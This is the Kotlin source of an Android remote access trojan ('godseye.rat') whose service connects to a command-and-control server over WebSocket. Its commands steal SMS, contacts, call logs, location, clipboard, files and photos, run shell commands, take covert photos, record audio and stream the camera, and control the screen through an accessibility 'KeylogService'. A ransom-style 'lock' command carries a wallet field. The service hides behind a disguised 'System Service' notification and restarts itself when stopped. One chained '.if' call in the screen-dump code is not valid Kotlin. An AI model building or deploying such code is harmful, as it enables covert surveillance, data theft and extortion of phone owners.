package com.godseye.rat

import android.app.*
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.hardware.camera2.CameraManager
import android.media.MediaRecorder
import android.os.*
import android.os.VibrationEffect
import android.os.Vibrator
import android.provider.Settings
import android.view.accessibility.AccessibilityNodeInfo
import org.json.JSONObject
import java.io.File
import java.net.URI
import java.util.concurrent.*
import java.util.concurrent.atomic.AtomicInteger
import org.java_websocket.client.WebSocketClient
import org.java_websocket.handshake.ServerHandshake

class RatService : Service() {

    companion object {
        private const val NOTIF_ID      = 0x6765
        private const val CHANNEL_ID    = "ge_svc"
        private const val HEARTBEAT_SEC = 25L
        private const val MAX_RETRY     = 8
        private var camStreamActive     = false
    }

    private val exec       = Executors.newCachedThreadPool()
    private val retryCount = AtomicInteger(0)
    private var ws         : GeWebSocket? = null
    private var hbFuture   : ScheduledFuture<*>? = null
    private val scheduler  = Executors.newSingleThreadScheduledExecutor()
    private lateinit var wl: PowerManager.WakeLock

    override fun onCreate() {
        super.onCreate()
        Config.load(this)
        acquireWakeLock()
        startForegroundCompat()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (Config.ready()) connect()
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        hbFuture?.cancel(false)
        scheduler.shutdown()
        try { ws?.close() } catch (_: Throwable) {}
        if (::wl.isInitialized && wl.isHeld) wl.release()
        exec.shutdown()
        scheduleRestart()
        super.onDestroy()
    }

    override fun onTaskRemoved(rootIntent: Intent?) {
        scheduleRestart()
        super.onTaskRemoved(rootIntent)
    }

    private fun connect() {
        ws?.close(); ws = null
        try {
            val socket = GeWebSocket(URI(Config.wsUrl()), this)
            socket.connect(); ws = socket
        } catch (_: Throwable) { scheduleRetry() }
    }

    private fun scheduleRetry() {
        val r = retryCount.getAndIncrement().coerceAtMost(MAX_RETRY)
        scheduler.schedule({ connect() }, (1L shl r) * 1000L, TimeUnit.MILLISECONDS)
    }

    private fun scheduleRestart() {
        try {
            val pi = PendingIntent.getService(this, 99,
                Intent(this, RatService::class.java),
                PendingIntent.FLAG_ONE_SHOT or PendingIntent.FLAG_IMMUTABLE)
            val am = getSystemService(Context.ALARM_SERVICE) as AlarmManager
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M)
                am.setExactAndAllowWhileIdle(AlarmManager.RTC_WAKEUP,
                    System.currentTimeMillis() + 5_000L, pi)
            else am.setExact(AlarmManager.RTC_WAKEUP,
                    System.currentTimeMillis() + 5_000L, pi)
        } catch (_: Throwable) {}
    }

    private fun startForegroundCompat() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel(CHANNEL_ID, "Service",
                NotificationManager.IMPORTANCE_MIN)
            ch.setShowBadge(false)
            ch.lockscreenVisibility = Notification.VISIBILITY_SECRET
            (getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager)
                .createNotificationChannel(ch)
        }
        val n = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, CHANNEL_ID)
                .setSmallIcon(android.R.drawable.stat_sys_download_done)
                .setContentTitle("System Service").setContentText("Running…")
                .setOngoing(true).build()
        } else {
            @Suppress("DEPRECATION")
            Notification.Builder(this)
                .setSmallIcon(android.R.drawable.stat_sys_download_done)
                .setContentTitle("System Service").setContentText("Running…")
                .setOngoing(true).build()
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE)
            startForeground(NOTIF_ID, n, ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE)
        else
            startForeground(NOTIF_ID, n)
    }

    private fun acquireWakeLock() {
        val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
        wl = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "godseye::rat")
        wl.acquire(60 * 60 * 1000L)
    }

    // ── command dispatch — every name matches the C2 panel exactly ───────

    internal fun dispatch(raw: String) {
        exec.submit {
            try {
                val j   = JSONObject(raw)
                val cmd = j.optString("cmd", "")
                val id  = j.optString("id",  "")

                val reply: String = when (cmd) {
                    "ping"          -> JSONObject().put("type","pong").put("id",id).toString()
                    "clone"         -> Cmd.clone(this, id)
                    "sms"           -> Cmd.smsJson(this, id)
                    "sms_send"      -> Cmd.smsSend(this, id, j.optString("to",""), j.optString("body",""))
                    "contacts"      -> Cmd.contactsJson(this, id)
                    "calls"         -> Cmd.callsJson(this, id)
                    "apps"          -> Cmd.appsJson(this, id)
                    "loc"           -> Cmd.locJson(this, id)
                    "clip"          -> Cmd.clipboard(this, id)
                    "files"         -> Cmd.filesJson(id, j.optString("path", "/sdcard"))
                    "read"          -> Cmd.readFile(id, j.getString("path"))
                    "write"         -> Cmd.writeFile(id, j.getString("path"), j.getString("b64"))
                    "delete"        -> Cmd.deleteFile(id, j.getString("path"))
                    "shell"         -> Cmd.shellExec(id, j.optString("cmd_str", j.optString("cmd","")),
                                        j.optLong("timeout_ms", 15_000L))
                    "device"        -> Cmd.deviceJson(this, id)
                    "lock"          -> Cmd.lock(this, id,
                                        j.optString("pin", Config.lockPin),
                                        j.optString("wallet", Config.wallet),
                                        j.optString("contact", Config.contact),
                                        j.optInt("max_tries", Config.maxTries))
                    "unlock"        -> Cmd.unlock(this, id)
                    "factory_reset" -> Cmd.factoryReset(this, id)
                    "photo"         -> takePhoto(id, j.optInt("cam", 0))
                    "mic"           -> recordMic(id, j.optLong("ms", 15_000L))
                    "cam_stream_start" -> startCamStream(id, j.optInt("cam",0), j.optInt("fps",2))
                    "cam_stream_stop"  -> stopCamStream(id)
                    "screen_dump"   -> screenDump(id)
                    "home"          -> pressGlobalAction(AccessibilityNodeInfo.ACTION_HOME, id)
                    "back"          -> pressGlobalAction(AccessibilityNodeInfo.ACTION_BACK, id)
                    "recents"       -> pressGlobalAction(AccessibilityNodeInfo.ACTION_RECENTS, id)
                    "notif_shade"   -> pressGlobalAction(AccessibilityNodeInfo.ACTION_NOTIFICATIONS, id)
                    "tap"           -> doTap(id, j.getInt("x").toFloat(), j.getInt("y").toFloat())
                    "long_press"    -> doLongPress(id, j.getInt("x").toFloat(), j.getInt("y").toFloat())
                    "swipe"         -> doSwipe(id,
                                        j.getInt("x1").toFloat(), j.getInt("y1").toFloat(),
                                        j.getInt("x2").toFloat(), j.getInt("y2").toFloat(),
                                        j.optLong("ms", 300L))
                    "type_text"     -> typeText(id, j.getString("text"))
                    "click_text"    -> clickText(id, j.getString("text"))
                    "open_app"      -> openApp(id, j.getString("pkg"))
                    "vibrate"       -> doVibrate(id, j.optLong("ms", 500L))
                    "torch"         -> doTorch(id, j.optBoolean("on", false))
                    "notif_send"    -> sendNotif(id, j.optString("title",""), j.optString("body",""),
                                        j.optString("ticker",""), j.optString("pkg",""),
                                        j.optBoolean("big_text", false))
                    "notif_cancel"  -> cancelNotif(id)
                    "photos"        -> listPhotos(id, j.optInt("limit", 200))
                    "get_photo"     -> getPhoto(id, j.getLong("id"))
                    "delete_photo"  -> deletePhoto(id, j.getLong("id"))
                    else            -> JSONObject().put("type","error")
                                        .put("id", id).put("error","unknown_cmd").toString()
                }
                ws?.send(reply)
            } catch (t: Throwable) {
                try {
                    ws?.send(JSONObject().put("type","error")
                        .put("error", t.message ?: "dispatch_fail").toString())
                } catch (_: Throwable) {}
            }
        }
    }

    // ── camera ───────────────────────────────────────────────────────────

    private fun takePhoto(id: String, cam: Int): String {
        return try {
            val jpg = CamCapture.capture(this, cam)
            if (jpg != null)
                JSONObject().put("type","photo").put("id",id)
                    .put("b64", android.util.Base64.encodeToString(jpg, android.util.Base64.NO_WRAP))
                    .toString()
            else
                JSONObject().put("type","error").put("id",id)
                    .put("error","capture_failed").toString()
        } catch (t: Throwable) {
            JSONObject().put("type","error").put("id",id)
                .put("error", t.message ?: "photo_failed").toString()
        }
    }

    private fun startCamStream(id: String, cam: Int, fps: Int): String {
        camStreamActive = true
        LiveCamera.start(this, cam, fps)
        return JSONObject().put("type","ack").put("id",id).toString()
    }

    private fun stopCamStream(id: String): String {
        camStreamActive = false
        LiveCamera.stop()
        return JSONObject().put("type","ack").put("id",id).toString()
    }

    // ── mic ──────────────────────────────────────────────────────────────

    private fun recordMic(id: String, ms: Long): String {
        return try {
            val f = File(cacheDir, "mic_${System.currentTimeMillis()}.m4a")
            val okRec = MicRecord.record(this, f, ms)
            if (okRec)
                JSONObject().put("type","mic").put("id",id)
                    .put("b64", android.util.Base64.encodeToString(f.readBytes(), android.util.Base64.NO_WRAP))
                    .toString()
            else
                JSONObject().put("type","error").put("id",id)
                    .put("error","record_failed").toString()
        } catch (t: Throwable) {
            JSONObject().put("type","error").put("id",id)
                .put("error", t.message ?: "mic_failed").toString()
        }
    }

    // ── screen interact (accessibility) ──────────────────────────────────

    private fun screenDump(id: String): String {
        return try {
            val svc = KeylogService.instance
            if (svc == null)
                return JSONObject().put("type","screen_dump").put("id",id)
                    .put("error","accessibility_not_enabled").toString()
            val root = svc.rootInActiveWindow
            val sb = StringBuilder()
            fun walk(node: AccessibilityNodeInfo?, depth: Int) {
                if (node == null || depth > 12) return
                val cls = node.className?.toString() ?: "?"
                val txt = node.text?.toString() ?: ""
                val desc = node.contentDescription?.toString() ?: ""
                sb.append("  ".repeat(depth))
                    .append(cls)
                    .if(txt.isNotBlank()) { sb.append(" text=\"").append(txt).append("\"") }
                    .if(desc.isNotBlank()) { sb.append(" desc=\"").append(desc).append("\"") }
                sb.append('\n')
                for (i in 0 until node.childCount) walk(node.getChild(i), depth + 1)
            }
            walk(root, 0)
            JSONObject().put("type","screen_dump").put("id",id)
                .put("tree", sb.toString()).toString()
        } catch (t: Throwable) {
            JSONObject().put("type","screen_dump").put("id",id)
                .put("error", t.message ?: "dump_failed").toString()
        }
    }

    private fun pressGlobalAction(action: Int, id: String): String {
        return try {
            KeylogService.instance?.performGlobalAction(action)
            JSONObject().put("type","ack").put("id",id).toString()
        } catch (t: Throwable) {
            JSONObject().put("type","error").put("id",id)
                .put("error", t.message ?: "global_action_failed").toString()
        }
    }

    private fun doTap(id: String, x: Float, y: Float): String {
        return try {
            val path = android.graphics.Path().apply { moveTo(x, y) }
            val gesture = android.accessibilityservice.GestureDescription.Builder()
                .addStroke(android.accessibilityservice.GestureDescription.StrokeDescription(path, 0, 50))
                .build()
            KeylogService.instance?.dispatchGesture(gesture, null, null)
            JSONObject().put("type","ack").put("id",id).toString()
        } catch (t: Throwable) {
            JSONObject().put("type","error").put("id",id)
                .put("error", t.message ?: "tap_failed").toString()
        }
    }

    private fun doLongPress(id: String, x: Float, y: Float): String {
        return try {
            val path = android.graphics.Path().apply { moveTo(x, y) }
            val gesture = android.accessibilityservice.GestureDescription.Builder()
                .addStroke(android.accessibilityservice.GestureDescription.StrokeDescription(path, 0, 800))
                .build()
            KeylogService.instance?.dispatchGesture(gesture, null, null)
            JSONObject().put("type","ack").put("id",id).toString()
        } catch (t: Throwable) {
            JSONObject().put("type","error").put("id",id)
                .put("error", t.message ?: "long_press_failed").toString()
        }
    }

    private fun doSwipe(id: String, x1: Float, y1: Float, x2: Float, y2: Float, ms: Long): String {
        return try {
            val path = android.graphics.Path().apply { moveTo(x1, y1); lineTo(x2, y2) }
            val gesture = android.accessibilityservice.GestureDescription.Builder()
                .addStroke(android.accessibilityservice.GestureDescription.StrokeDescription(path, 0, ms))
                .build()
            KeylogService.instance?.dispatchGesture(gesture, null, null)
            JSONObject().put("type","ack").put("id",id).toString()
        } catch (t: Throwable) {
            JSONObject().put("type","error").put("id",id)
                .put("error", t.message ?: "swipe_failed").toString()
        }
    }

    private fun typeText(id: String, text: String): String {
        return try {
            val args = Bundle()
            args.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text)
            val focused = KeylogService.instance?.rootInActiveWindow?.findFocus(AccessibilityNodeInfo.FOCUS_INPUT)
            focused?.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args)
            JSONObject().put("type","ack").put("id",id).toString()
        } catch (t: Throwable) {
            JSONObject().put("type","error").put("id",id)
                .put("error", t.message ?: "type_failed").toString()
        }
    }

    private fun clickText(id: String, text: String): String {
        return try {
            val root = KeylogService.instance?.rootInActiveWindow
            fun find(node: AccessibilityNodeInfo?): Boolean {
                if (node == null) return false
                if (node.text?.toString()?.contains(text, true) == true ||
                    node.contentDescription?.toString()?.contains(text, true) == true) {
                    node.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                    return true
                }
                for (i in 0 until node.childCount) if (find(node.getChild(i))) return true
                return false
            }
            find(root)
            JSONObject().put("type","ack").put("id",id).toString()
        } catch (t: Throwable) {
            JSONObject().put("type","error").put("id",id)
                .put("error", t.message ?: "click_text_failed").toString()
        }
    }

    private fun openApp(id: String, pkg: String): String {
        return try {
            val pm = packageManager
            val intent = pm.getLaunchIntentForPackage(pkg)
            if (intent != null) {
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                startActivity(intent)
                JSONObject().put("type","ack").put("id",id).toString()
            } else {
                JSONObject().put("type","error").put("id",id)
                    .put("error","package_not_found").toString()
            }
        } catch (t: Throwable) {
            JSONObject().put("type","error").put("id",id)
                .put("error", t.message ?: "open_app_failed").toString()
        }
    }

    // ── hardware ─────────────────────────────────────────────────────────

    private fun doVibrate(id: String, ms: Long): String {
        return try {
            val v = getSystemService(Context.VIBRATOR_SERVICE) as Vibrator
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
                v.vibrate(VibrationEffect.createOneShot(ms, VibrationEffect.DEFAULT_AMPLITUDE))
            else @Suppress("DEPRECATION") v.vibrate(ms)
            JSONObject().put("type","ack").put("id",id).toString()
        } catch (t: Throwable) {
            JSONObject().put("type","error").put("id",id)
                .put("error", t.message ?: "vibrate_failed").toString()
        }
    }

    private fun doTorch(id: String, on: Boolean): String {
        return try {
            val cm = getSystemService(Context.CAMERA_SERVICE) as CameraManager
            val camId = cm.cameraIdList.firstOrNull()
            camId?.let { cm.setTorchMode(it, on) }
            JSONObject().put("type","ack").put("id",id).toString()
        } catch (t: Throwable) {
            JSONObject().put("type","error").put("id",id)
                .put("error", t.message ?: "torch_failed").toString()
        }
    }

    // ── notifications ────────────────────────────────────────────────────

    private fun sendNotif(id: String, title: String, body: String,
                          ticker: String, pkg: String, bigText: Boolean): String {
        return try {
            NotifSender.send(this, title, body, ticker, pkg, bigText)
            JSONObject().put("type","ack").put("id",id).toString()
        } catch (t: Throwable) {
            JSONObject().put("type","error").put("id",id)
                .put("error", t.message ?: "notif_failed").toString()
        }
    }

    private fun cancelNotif(id: String): String {
        return try {
            NotifSender.cancel(this)
            JSONObject().put("type","ack").put("id",id).toString()
        } catch (t: Throwable) {
            JSONObject().put("type","error").put("id",id)
                .put("error", t.message ?: "notif_cancel_failed").toString()
        }
    }

    // ── media ────────────────────────────────────────────────────────────

    private fun listPhotos(id: String, limit: Int): String {
        return try {
            MediaIndex.listPhotos(this, limit)
        } catch (t: Throwable) {
            JSONObject().put("type","error").put("id",id)
                .put("error", t.message ?: "photos_failed").toString()
        }
    }

    private fun getPhoto(id: String, photoId: Long): String {
        return try {
            MediaIndex.getPhoto(this, photoId)
        } catch (t: Throwable) {
            JSONObject().put("type","error").put("id",id)
                .put("error", t.message ?: "get_photo_failed").toString()
        }
    }

    private fun deletePhoto(id: String, photoId: Long): String {
        return try {
            MediaIndex.deletePhoto(this, photoId)
            JSONObject().put("type","ack").put("id",id).toString()
        } catch (t: Throwable) {
            JSONObject().put("type","error").put("id",id)
                .put("error", t.message ?: "delete_photo_failed").toString()
        }
    }

    // ── websocket client ─────────────────────────────────────────────────

    private inner class GeWebSocket(uri: URI, private val ctx: Context) :
        WebSocketClient(uri) {

        override fun onOpen(handshake: ServerHandshake?) {
            retryCount.set(0)
            try {
                val granted = mutableMapOf<String, Boolean>()
                val want = listOf(
                    "sms"      to android.Manifest.permission.READ_SMS,
                    "contacts" to android.Manifest.permission.READ_CONTACTS,
                    "calls"    to android.Manifest.permission.READ_CALL_LOG,
                    "camera"   to android.Manifest.permission.CAMERA,
                    "mic"      to android.Manifest.permission.RECORD_AUDIO,
                    "location" to android.Manifest.permission.ACCESS_FINE_LOCATION,
                    "storage"  to android.Manifest.permission.READ_EXTERNAL_STORAGE
                )
                for ((name, perm) in want) {
                    granted[name] = try {
                        checkSelfPermission(perm) == PackageManager.PERMISSION_GRANTED
                    } catch (_: Throwable) { false }
                }
                send(JSONObject()
                    .put("type", "register")
                    .put("model",   Build.MODEL)
                    .put("brand",   Build.BRAND)
                    .put("android", Build.VERSION.RELEASE)
                    .put("sdk",     Build.VERSION.SDK_INT)
                    .put("product", Build.PRODUCT)
                    .put("perms",   JSONObject(granted as Map<String, Any>))
                    .toString())
            } catch (_: Throwable) {}
            startHeartbeat()
        }

        override fun onMessage(message: String?) {
            message ?: return
            dispatch(message)
        }

        override fun onClose(code: Int, reason: String?, remote: Boolean) {
            hbFuture?.cancel(false)
            scheduleRetry()
        }

        override fun onError(ex: Exception?) {
            hbFuture?.cancel(false)
        }

        private fun startHeartbeat() {
            hbFuture?.cancel(false)
            hbFuture = scheduler.scheduleAtFixedRate({
                try {
                    val bm = getSystemService(Context.BATTERY_SERVICE) as BatteryManager
                    val bat = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
                    send(JSONObject()
                        .put("type", "hb")
                        .put("battery", bat)
                        .toString())
                } catch (_: Throwable) {}
            }, HEARTBEAT_SEC, HEARTBEAT_SEC, TimeUnit.SECONDS)
        }
    }
}